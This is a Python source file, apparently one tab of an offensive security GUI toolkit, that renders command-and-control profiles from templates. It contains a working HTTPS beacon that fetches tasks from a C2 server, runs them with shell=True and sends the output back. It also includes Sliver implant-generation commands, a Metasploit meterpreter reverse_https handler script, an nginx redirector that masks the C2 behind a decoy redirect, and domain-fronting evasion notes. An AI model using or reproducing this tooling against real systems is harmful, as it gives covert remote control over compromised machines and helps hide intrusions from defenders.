"""C2 profiles: beacon configs, redirectors and framework resources."""

import os
from tkinter import ttk, filedialog

from utils import BaseTab

KINDS = [
    "beacon-https",
    "sliver-http",
    "sliver-mtls",
    "msf-handler",
    "nginx-redirector",
    "domain-fronting",
]

BEACON = r'''#!/usr/bin/env python3
"""HTTPS beacon with sleep + jitter. pip install requests."""
import time, random, subprocess, requests, urllib3
urllib3.disable_warnings()

C2 = "https://__HOST__/__PATH__"
SLEEP = __SLEEP__
JITTER = 0.3
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36"


def wait():
    time.sleep(SLEEP * (1 + random.uniform(-JITTER, JITTER)))


def main():
    while True:
        try:
            r = requests.post(C2, headers={"User-Agent": UA}, timeout=20, verify=False)
            task = r.json().get("task")
            if task:
                out = subprocess.check_output(task, shell=True,
                                              stderr=subprocess.STDOUT)
                requests.post(C2, data=out, headers={"User-Agent": UA}, verify=False)
        except Exception:
            pass
        wait()


if __name__ == "__main__":
    main()
'''

SLIVER_HTTP = '''# Sliver - HTTP listener + implant
# in the sliver console:
sliver > profiles new --http 0.0.0.0:__LPORT__ --lhost __LHOST__ __NAME__
sliver > generate --profile __NAME__ --os linux --arch amd64 --save /tmp/implant
sliver > https --lhost __LHOST__ --lport __LPORT__

# optional: domain fronting via --domain
#   profiles new --http 0.0.0.0:__LPORT__ --lhost __LHOST__ --domain __HOST__ __NAME__
'''

SLIVER_MTLS = '''# Sliver - mTLS listener + implant
sliver > mtls --lhost __LHOST__ --lport __LPORT__
sliver > profiles new --mtls __LHOST__:__LPORT__ __NAME__
sliver > generate --profile __NAME__ --os windows --arch amd64 --save /tmp/implant.exe
'''

MSF_HANDLER = '''# Metasploit resource script
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST __LHOST__
set LPORT __LPORT__
set ExitOnSession false
set EnableStageEncoding true
exploit -j -z

# linux alternative:
# set PAYLOAD linux/x64/meterpreter/reverse_tcp
'''

NGINX = '''# nginx redirector -> real C2 at __LHOST__:__LPORT__
# clients hit __HOST__/__PATH__; everything else looks like a normal site
server {
    listen 443 ssl http2;
    server_name __HOST__;

    ssl_certificate     /etc/letsencrypt/live/__HOST__/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/__HOST__/privkey.pem;

    location /__PATH__ {
        proxy_pass https://__LHOST__:__LPORT__;
        proxy_ssl_server_name on;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $remote_addr;
        proxy_redirect off;
    }

    location / {
        return 302 https://www.google.com;
    }
}
'''

FRONTING = '''# Domain fronting notes
# client connects to CDN edge for a high-reputation host, but sends
# the real Host header for your origin. CDN routes on Host.

Client side (beacon):
  C2 = "https://cdn.legit-provider.com"        # TLS SNI -> CDN
  Host header override -> "__HOST__"           # routed to your origin

Edge / origin:
  - put your C2 behind a CDN that honours the Host header
  - __HOST__ must resolve to the CDN, not directly to __LHOST__
  - use /__PATH__ as the callback URI to blend with normal traffic

Checklist:
  [ ] TLS cert valid for the fronted SNI
  [ ] Host header override supported by client lib
  [ ] fallback page returns 302 for non-beacon paths
  [ ] jitter + sleep tuned (see beacon-https profile)
'''


def build(kind: str, lhost: str, lport: str, host: str, path: str, sleep: str) -> str:
    name = "rtk"
    subs = {
        "__LHOST__": lhost, "__LPORT__": lport, "__HOST__": host,
        "__PATH__": path.strip("/") or "api/v1/ping", "__SLEEP__": sleep,
        "__NAME__": name,
    }
    table = {
        "beacon-https": BEACON,
        "sliver-http": SLIVER_HTTP,
        "sliver-mtls": SLIVER_MTLS,
        "msf-handler": MSF_HANDLER,
        "nginx-redirector": NGINX,
        "domain-fronting": FRONTING,
    }
    out = table[kind]
    for k, v in subs.items():
        out = out.replace(k, v)
    return out


class C2Tab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "C2",
                         "Build command-and-control infrastructure profiles: "
                         "HTTPS beacons with jitter, Sliver/Metasploit resources, "
                         "nginx redirectors and domain-fronting notes.")

        self.kind = ttk.Combobox(self.controls, values=KINDS, width=18, state="readonly")
        self.kind.set("beacon-https")
        self.kind.pack(side="left", padx=(0, 6))

        self.label("LHOST")
        self.lhost = self.entry(14)
        self.lhost.insert(0, "10.10.14.5")
        self.label("LPORT")
        self.lport = self.entry(6)
        self.lport.insert(0, "443")
        self.label("host")
        self.host = self.entry(18)
        self.host.insert(0, "cdn.example.com")
        self.label("path")
        self.path = self.entry(12)
        self.path.insert(0, "api/v1/ping")
        self.label("sleep")
        self.sleep = self.entry(5)
        self.sleep.insert(0, "60")

        row2 = ttk.Frame(self)
        row2.pack(fill="x", pady=(0, 8), before=self.output)
        ttk.Button(row2, text="Generate", command=self.do_generate).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Save", command=self.do_save).pack(side="left", padx=(0, 6))
        ttk.Button(row2, text="Clear", command=self.clear).pack(side="left")

        self.add_input(14)
        self.input.insert("1.0", "# generated profile appears here")
        self.log("[c2] pick a profile, fill the fields, generate. "
                 "redirector/fronting profiles ignore LHOST/LPORT where n/a.")

    def do_generate(self):
        src = build(
            self.kind.get(), self.lhost.get().strip(), self.lport.get().strip(),
            self.host.get().strip(), self.path.get().strip(),
            self.sleep.get().strip() or "60",
        )
        self.input.delete("1.0", "end")
        self.input.insert("1.0", src)
        self.log(f"[+] rendered {self.kind.get()} profile")

    def do_save(self):
        src = self.get_input()
        if not src.strip() or src.startswith("# generated"):
            self.log("[!] generate first")
            return
        ext = ".py" if "beacon" in self.kind.get() else ".txt"
        if self.kind.get() == "nginx-redirector":
            ext = ".conf"
        path = filedialog.asksaveasfilename(
            initialfile=f"c2_{self.kind.get()}{ext}",
            filetypes=[("all", "*.*")])
        if not path:
            return
        with open(path, "w") as f:
            f.write(src)
        os.chmod(path, 0o755)
        self.log(f"[+] saved {path}")
